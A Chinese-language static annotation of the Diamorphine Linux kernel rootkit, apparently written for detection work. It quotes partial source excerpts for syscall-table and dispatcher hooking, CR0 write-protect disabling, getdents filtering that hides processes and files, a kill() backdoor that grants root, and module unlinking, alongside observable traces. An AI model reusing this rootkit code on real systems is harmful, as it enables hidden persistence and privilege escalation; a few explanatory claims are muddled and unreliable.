# Diamorphine：系统调用表篡改与隐藏机制注释

本文只做静态注释，绑定 `上游原文/Diamorphine/diamorphine.c` 与 `diamorphine.h` 的实际行号。代码块是上游原文的节选（标题标出源行范围），保留的语句和字段名未改动，`// ...` 表示删去的中间行；代码块外的段落是补写说明。完整原文以 [diamorphine.c](../上游原文/Diamorphine/diamorphine.c) 与 [diamorphine.h](../上游原文/Diamorphine/diamorphine.h) 为准。上游为 BSD-3-Clause（`LICENSE.txt`），源文件 `MODULE_LICENSE("Dual BSD/GPL")`（`diamorphine.c:709`），提交 `7f0aaf1a60797558330b2a30f45017a255da38ef`。**未编译，未加载，未在任何内核上执行。**

## 1. 常量与私有约定

原文摘录，`diamorphine.h:40-50`：

```c
#define MAGIC_PREFIX "diamorphine_secret"

#define PF_INVISIBLE 0x01000000

#define MODULE_NAME "diamorphine"

enum {
	SIGINVIS = 31,
	SIGSUPER = 64,
	SIGMODINVIS = 63,
};
```

注释：

- `MAGIC_PREFIX` 是**文件隐藏的前缀**：凡是 `getdents64`/`getdents` 返回的名字以该字符串开头即被过滤（见第 4 节），不是给文件打内核标记——这与通常的“inode 标记 + 在 filldir 里跳过”思路不同，纯输出层过滤。
- `PF_INVISIBLE` 复用 `task_struct.flags` 中未在主线定义的高位（`0x01000000`），`kill(pid, 31)` 时与目标 task 的 `flags` 异或翻转（第 5 节）。这是“进程号按需隐藏”的开关。
- `SIGINVIS=31`、`SIGSUPER=64`、`SIGMODINVIS=63` 都是 `kill(2)` 的合法 `sig` 数值范围（Linux 上 32 以下为普通或实时信号之外的编号，`kill` 系统调用对这个编号不做合法信号校验时会被模块先处理）。这三个编号只由本模块约定，不能与正常信号语义混用。

## 2. 符号解析：kprobe 取 `kallsyms_lookup_name`

原文摘录，`diamorphine.c:100-113`：

```c
unsigned long resolve_sym(char *symbol)
{
#ifdef KPROBE_LOOKUP
	if (kallsyms_lookup_name_ == NULL) {
		if (register_kprobe(&kp) < 0 || kp.addr == NULL)
			return 0;
		kallsyms_lookup_name_ = (kallsyms_lookup_name_t) kp.addr;
		unregister_kprobe(&kp);
	}
	return kallsyms_lookup_name_(symbol);
#else
	return kallsyms_lookup_name(symbol);
#endif
}
```

条件编译开关在 `diamorphine.h:58-65`：

```c
#if LINUX_VERSION_CODE < KERNEL_VERSION(2, 6, 26) || LINUX_VERSION_CODE >= KERNEL_VERSION(5, 7, 0)
#define KPROBE_LOOKUP 1
#include <linux/kprobes.h>
static struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
#endif
```

注释：

- 5.7 之后 `kallsyms_lookup_name()` 不再 `EXPORT_SYMBOL`（主线未导出给模块），直接引用会在模块链接时得到 `Unknown symbol`。本模块的绕法不是自己查 kallsyms 表，而是注册一个 `symbol_name = "kallsyms_lookup_name"` 的 `struct kprobe`：内核在 `register_kprobe()` 路径里按符号名查出地址写进 `kp.addr`，模块读走该地址后立即 `unregister_kprobe`。内核侧依据是 `kernel/kprobes.c:70-74` 的 `kprobe_lookup_name()` 最终调用 `kallsyms_lookup_name()`，以及 `kprobes.c:1625` 起 `register_kprobe()` 经 `_kprobe_addr()`（`1492-1495`）解析 `symbol_name`。这是“用 kprobe 接口当符号表查询器”的手法，`ftrace-hook` 的 `lookup_name()`（`ftrace_hook.c:23-35`）用同一思路。
- 只读取 `kp.addr` 一次后 `unregister_kprobe`，说明模块**不想留下 kprobe**：`/sys/kernel/debug/kprobes/list`（`Documentation/trace/kprobes.rst` 描述）里看不到注册项，这也是“kprobe 列表看不出来”的盲区成因之一。

## 3. 系统调用表定位与 5.7+ 的分发器改写

原文摘录，`diamorphine.c:116-165`（节选）：

```c
unsigned long *
get_syscall_table_bf(void)
{
	unsigned long *syscall_table;
#if LINUX_VERSION_CODE <= KERNEL_VERSION(4, 4, 0)
	unsigned long int i;
	...
#endif

	/*
	 * KALLSYMS_ALL exposes sys_call_table even on old kernels, where it is
	 * not exported.  Prefer it over the brute-force scan below.
	 */
	syscall_table = (unsigned long *)resolve_sym("sys_call_table");
	if (syscall_table)
		return syscall_table;

#if LINUX_VERSION_CODE <= KERNEL_VERSION(4, 4, 0)
	...
	for (i = (unsigned long int)sys_close; i < ULONG_MAX;
			i += sizeof(void *)) {
		syscall_table = (unsigned long *)i;

		if (syscall_table[__NR_close] == (unsigned long)sys_close)
			return syscall_table;
	}
#endif
	return NULL;
}
```

注释：

- 新内核首选 `resolve_sym("sys_call_table")`：只要内核开启 `CONFIG_KALLSYMS_ALL`，数据符号也进 kallsyms，就能按名查到。旧内核（≤ 4.4）`sys_call_table` 不在 kallsyms 时，从 `sys_close` 的地址起按指针步长向上线性扫描，用“表中 `__NR_close` 槽位等于 `sys_close` 地址”做特征匹配（ARM32 另向下扫到 `_stext`）。
- 这一步的观测点：`/proc/kallsyms` 是否暴露 `sys_call_table` 取决于 `kptr_restrict`/`perf_event_paranoid` 与 `kallsyms_show_value()`（`kernel/kallsyms.c:853` 起的 `kallsyms_open`）；模块的 `resolve_sym` 走的是内核函数 `kallsyms_lookup_name()`，不受用户态可读性的限制。也就是说**用户态看不到 `sys_call_table` 不等于模块拿不到**。

### 3.1 5.7+ x86_64：改分发器里的相对调用

原文摘录，`diamorphine.c:564-584`：

```c
void flipswitch_func(void *target_func, void *hacked_func) {
	unsigned char *func_ptr = (unsigned char *)sys_call;
	size_t i;

	for (i = 0; i < DUMP_SIZE - 4; ++i) {
		if (func_ptr[i] == 0xe9 || func_ptr[i] == 0xe8) {
			int32_t rel = *(int32_t *)(func_ptr + i + 1);
			void *call_addr = (void *)((uintptr_t)sys_call + i + 5 + rel);

			if (call_addr == target_func) {

				int32_t new_rel = (uintptr_t)hacked_func - ((uintptr_t)sys_call + i + 5);
				int hooked_offset = i + 1;

				memcpy(func_ptr + hooked_offset, &new_rel, sizeof(new_rel));
				break;
			}
		}
	}
}
```

注释：

- 5.7 起 x86_64 的系统调用入口改由 `x64_sys_call(struct pt_regs *)` 分发（32 位兼容 `ia32_sys_call`），`sys_call_table` 仍是数据表但调用路径会经由汇编 stub 与分发函数。仅改 `sys_call_table` 条目可能不生效，本实现因此在分发器机器码里找形如 `E8 rel32`（call）或 `E9 rel32`（jmp）的 5 字节指令，重算相对偏移为 `hacked - (sys_call + i + 5)` 并写回立即数（`diamorphine.c:565-584`）。
- `DUMP_SIZE` 为 `0x5000`（`diamorphine.h:53`），即只在分发器起始 20 KB 内扫描。这个改动**不触碰 `sys_call_table` 数据页**，因此只盯“系统调用表条目是否被改写”的完整性校验会漏掉；反过来，内核 `.text` 页里那 4 个偏移字节的变化需要做代码页哈希或执行流核对才能看到。
- 注意 `sys_call` 的取值在 `diamorphine_init`：`resolve_sym("x64_sys_call")`（`diamorphine.c:621`）或 32 位下的 `resolve_sym("ia32_sys_call")`（`623`）。

### 3.2 写保护：x86 改 CR0.WP，ARM 走 vmap 别名

原文摘录，`diamorphine.c:449-458` 与 `526-534`：

```c
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0)
static inline void
write_cr0_forced(unsigned long val)
{
	unsigned long __force_order;

	asm volatile(
		"mov %0, %%cr0"
		: "+r"(val), "+m"(__force_order));
}
#endif
...
static inline void
unprotect_memory(void)
{
#if defined(CONFIG_X86) || defined(CONFIG_X86_64)
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 16, 0)
	write_cr0_forced(cr0 & ~0x00010000);
#else
	write_cr0(cr0 & ~0x00010000);
#endif
...
```

注释：

- `0x00010000` 是 CR0 的 WP 位（写保护）。清掉它后内核态可写只读页，`protect_memory()`（`diamorphine.c:499-524`）把 `cr0` 写回。`cr0 = read_cr0();` 在 `diamorphine.c:596` 保存。这是经典“关 WP 写 `.rodata`”手法；内核若启用 `CONFIG_STRICT_KERNEL_RWX`、`CONFIG_STRICT_MODULE_RWX` 或平台的 CR0 pinning（部分加固补丁会锁定 WP 位），此路不通，需要改走 `set_memory_rw`/`text_poke` 或 vmap 别名。
- ARM64/ARM 分支（`diamorphine.c:469-496`、`535-561`）在缺少 `update_mapping_prot` 时用 `vmap` 把 `sys_call_table` 的物理页映射成可写别名 `dia_sys_call_table_w`，修改通过别名进行，不改主映射权限。这提醒检测方：**“只读页从未变可写”不能证明表未被改**，物理页仍可能被别名写。

## 4. 隐藏进程与隐藏文件：`getdents64`/`getdents` 结果过滤

原文摘录，`diamorphine.c:192-266`（节选）：

```c
static long hacked_getdents64(const struct pt_regs *pt_regs) {
	...
	int ret = orig_getdents64(pt_regs), err;
	...
	kdirent = kzalloc(ret, GFP_KERNEL);
	...
	err = copy_from_user(kdirent, dirent, ret);
	...
	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;
	if (d_inode->i_ino == PROC_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
        namelen = dir->d_reclen - offsetof(struct linux_dirent64, d_name);
		if ((!proc && namelen >= strlen(MAGIC_PREFIX) &&
		(memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0))
		|| (proc &&
		is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	...
	return ret;
}
```

注释：

- 处理顺序：先调用原 `orig_getdents64` 让内核把真实目录项写进用户缓冲 → `copy_from_user` 拷回内核临时缓冲 → 遍历 `linux_dirent64` 链 → 过滤 → `copy_to_user` 拷回用户。过滤发生在**内核已经生成目录项之后、用户态读到之前**。
- 判断“是否在列 `/proc`”用的是 `d_inode->i_ino == PROC_ROOT_INO`（`PROC_ROOT_INO` 为 1，`diamorphine.c:37-43` 的兜底定义）。因此在 `/proc` 下按 `d_name` 解析为 pid 后看 `is_invisible(pid)`（`diamorphine.c:178-190`：`find_task(pid)->flags & PF_INVISIBLE`）；在其他目录下按文件名前缀 `diamorphine_secret` 判定。
- 过滤方式：若是首条目，减小 `ret` 并 `memmove` 后续全部上移；否则把该条目的 `d_reclen` 累加到前一条的 `d_reclen` 上（跨过它）。这是“改写链长度”的常用技巧，`ls`/`ps` 之类的调用方只按 `d_reclen` 步进，看不到被合并的条目。
- 与内核主线的结构对照：`/proc` 的目录项由 `fs/proc/base.c:3570-3614` 的 `proc_pid_readdir()` 通过 `next_tgid()` 遍历 pid namespace 生成（`has_pid_permissions(..., HIDEPID_INVISIBLE)` 可跳过隐藏 pid，`3601-3602`），而 Diamorphine 的 `find_task()`（`diamorphine.c:167-176`）用的是 `for_each_process(p)` 全局 task 链表。也就是说，**隐藏只发生在 getdents 输出层**：直接 `stat("/proc/<pid>")`、`/proc/<pid>/stat`、`/proc/<pid>/cmdline` 仍可访问；`kill(pid, 0)` 仍成功。检测侧应做“按 pid 区间逐个探测 `/proc/<pid>/stat`”而非只依赖 `ls /proc` 或 `ps`。
- 只过滤 `getdents64` 与（若存在）`getdents`；`/proc` 的 readdir 走的是 `proc_pid_readdir` 填的 `dir_context`，再由 VFS 的 `getdents64` 包一层，所以这条 hook 能覆盖。若进程用 `statx`/`openat` 直接访问，不经 getdents 的读取不受影响。

## 5. `kill` 后门：翻转 `PF_INVISIBLE`、提权、切模块显隐

原文摘录，`diamorphine.c:401-447`（节选）：

```c
long
hacked_kill(const struct pt_regs *pt_regs)
{
	...
	pid_t pid = (pid_t) pt_regs->di;
	int sig = (int) pt_regs->si;
	...
	struct task_struct *task;
	switch (sig) {
		case SIGINVIS:
			if ((task = find_task(pid)) == NULL)
				return -ESRCH;
			task->flags ^= PF_INVISIBLE;
			break;
		case SIGSUPER:
			give_root();
			break;
		case SIGMODINVIS:
			if (module_hidden) module_show();
			else module_hide();
			break;
		default:
			return orig_kill(pt_regs);
	}
	return 0;
}
```

注释：

- 三个私有 `sig` 值分别对应：`31` 翻转目标 `task_struct.flags` 的 `PF_INVISIBLE` 位（进程显隐开关，异或语义，可反复切换）；`64` 给**当前进程**提权到 root；`63` 切换本模块在 `/proc/modules` 列表中的显隐。
- `give_root()`（`diamorphine.c:346-374`）：`prepare_creds()` 分配新 cred，把 `uid/gid/euid/egid/suid/sgid/fsuid/fsgid` 全置 0，再 `commit_creds(newcreds)`。在 `kill` 路径里调用意味着**同进程之后的系统调用都以 root 凭证执行**。观测点：`commit_creds` 通常关联到 `proc`/`sys` 的审计事件；cred 变化不在 `execve` 时也可能被 LSM/`bpf_probe_commit_creds` 捕获。
- `default` 分支转给 `orig_kill`，所以普通信号不受影响（但 `orig_kill` 是保存的原始 `__NR_kill` 表项/分发目标，见第 6 节）。
- 这在检测上是“**非标准信号编号在 `kill` 系统调用被拦截后返回 0 而不投递**”的行为特征：用户态杀进程时对 `SIGINVIS=31` 之类编号会看到 `kill` 成功却没有杀/停效果；auditd 的 `kill` 记录或 seccomp 追踪能看到该调用与参数，但正常工具不会发 31/63/64。

## 6. 初始化与卸载：把钩子挂上

原文摘录，`diamorphine.c:587-673`（节选）：

```c
static int __init
diamorphine_init(void)
{
	__sys_call_table = get_syscall_table_bf();
	if (!__sys_call_table)
		return -1;
	dia_sys_call_table_w = __sys_call_table;
	...
	module_hide();
	tidy();
	...
	orig_getdents64 = (t_syscall)__sys_call_table[__NR_getdents64];
	orig_kill = (t_syscall)__sys_call_table[__NR_kill];
	...
	unprotect_memory();
	if (sys_call) {
		flipswitch_func((void *)orig_getdents64,
				(void *)hacked_getdents64);
		flipswitch_func((void *)orig_kill, (void *)hacked_kill);
	} else {
		dia_sys_call_table_w[__NR_getdents64] =
			(unsigned long) hacked_getdents64;
		dia_sys_call_table_w[__NR_kill] =
			(unsigned long) hacked_kill;
	}
	protect_memory();

	return 0;
}
```

注释：

- 保存原始函数指针的方式是从 `sys_call_table` 取槽位（`629-638`），再在关闭写保护后把槽位改成 `hacked_*`（`665-668`）或改分发器内的相对偏移（`654-656`，见 3.1）。卸载函数 `diamorphine_cleanup()`（`675-704`）做逆向恢复。
- `module_hide()`（`diamorphine.c:393-399`）保存 `module_previous = THIS_MODULE->list.prev;` 后 `list_del(&THIS_MODULE->list);`（`397`）——**把本模块从全局 `modules` 链表中摘掉**，`/proc/modules`（`kernel/module/procfs.c:49-63` 的 `m_start/m_next` 遍历的正是该链表 `modules`）因而看不到模块。`module_show()`（`386-391`）用 `list_add(&THIS_MODULE->list, module_previous)` 插回。
- `list_del()` 在主线（`include/linux/list.h:222-231`）会调 `__list_del_entry()` → `__list_del_entry_valid()`（`106-134`，仅 `CONFIG_DEBUG_LIST` 生效），然后把 `entry->next/prev` 置 `LIST_POISON1/2`。`CONFIG_DEBUG_LIST`（或 `CONFIG_BUG_ON_DATA_CORRUPTION`）在开启时能对“在未初始化/已摘链节点上再操作”报错，但**正常 `list_del` 自身不会报**——摘链在非调试内核上是静默成功的。
- **`tidy()`（`diamorphine.c:376-381`）**：

```c
static inline void
tidy(void)
{
	kfree(THIS_MODULE->sect_attrs);
	THIS_MODULE->sect_attrs = NULL;
}
```

它直接释放 `/sys/module/<mod>/sections/` 的属性数组，而不调用 `sysfs_remove_group()`。对照主线 `kernel/module/sysfs.c:130-142` 的 `remove_sect_attrs()`：主线会 `sysfs_remove_group(&mod->mkobj.kobj, &mod->sect_attrs->grp)` 再 `kfree`。所以 `ls /sys/module/diamorphine/sections` 会失败/消失（组属性数组已释放，但 kobject 里对应目录的引用没有按正常顺序清理，属潜在 UAF/不一致，属“异常痕迹”），而 `/sys/module/diamorphine/` 本身（`mod_sysfs_init` 在 `sysfs.c:339-369` 建立、`kobject_init_and_add`）仍在，`/sys/module/diamorphine/initstate`、`taint`、`refcnt` 等 modinfo 属性（`main.c:981-996` 的 `modinfo_attrs[]`，由 `sysfs.c:294-328` 的 `module_add_modinfo_attrs` 逐个建）通常可读。**`lsmod` 看不到 ≠ `/sys/module` 里没有该条目**：这是对照检查的依据。
- 模块隐藏只在 `/proc/modules` 层面；`/sys/module/diamorphine` 目录名直接暴露模块名，除非同时改 sysfs 或 kobject。`taint` 属性仍能显示（`show_taint`，`main.c:968-976`），taint 位是内核全局位图，不受摘链影响。

## 7. 注释与可观测痕迹小结

| 机制点 | 源行（`diamorphine.c`） | 内核侧依据 | 用户态可见痕迹 |
| --- | --- | --- | --- |
| `rename`/`rmmod` 用的模块名 `diamorphine` | `diamorphine.h:44` | `MODULE_NAME` | `/sys/module/diamorphine/` 存在、`/sys/kernel/notes` 等 |
| 摘 `modules` 链表 | `383-399` | `kernel/module/procfs.c:49-63` 遍历 `modules`；`list.h:222-231` | `lsmod`/`/proc/modules` 缺失该条目；`/sys/module/<name>` 仍在；`rmmod` 可按名字仍能卸载 |
| 释放 `sect_attrs` | `376-381` | `sysfs.c:130-142` 正常路径 | `/sys/module/[name]/sections` 缺失或访问失败 |
| 改 `x64_sys_call` 内 `call rel32` | `565-584`, `649-656` | `kernel/trace/ftrace.c` 等无关；属 `.text` 代码改 | 系统调用表条目不变、`.text` 页字节变；执行流核对 |
| 改 `sys_call_table` 槽位 | `665-668` | `include/linux/module.h` 无关 | `sys_call_table` 指针对比（若可读 kallsyms/内存）、kprobe/ftrace 无注册记录 |
| `getdents` 输出过滤 | `193-266`, `270-343` | `fs/proc/base.c:3570-3614` | 按 pid 直读 `/proc/<pid>` 仍可见；`MAGIC_PREFIX` 文件 `ls` 不可见但 `open` 可得 |
| `kill` 私有信号 | `403-447` | — | `kill(pid,31/63/64)` 被吞；auditd `SYSCALL kill` 记录 |

上游为 BSD-3-Clause，提交与取得日期见 [上游原文/README.md](../上游原文/README.md)。未编译、未加载、未执行。
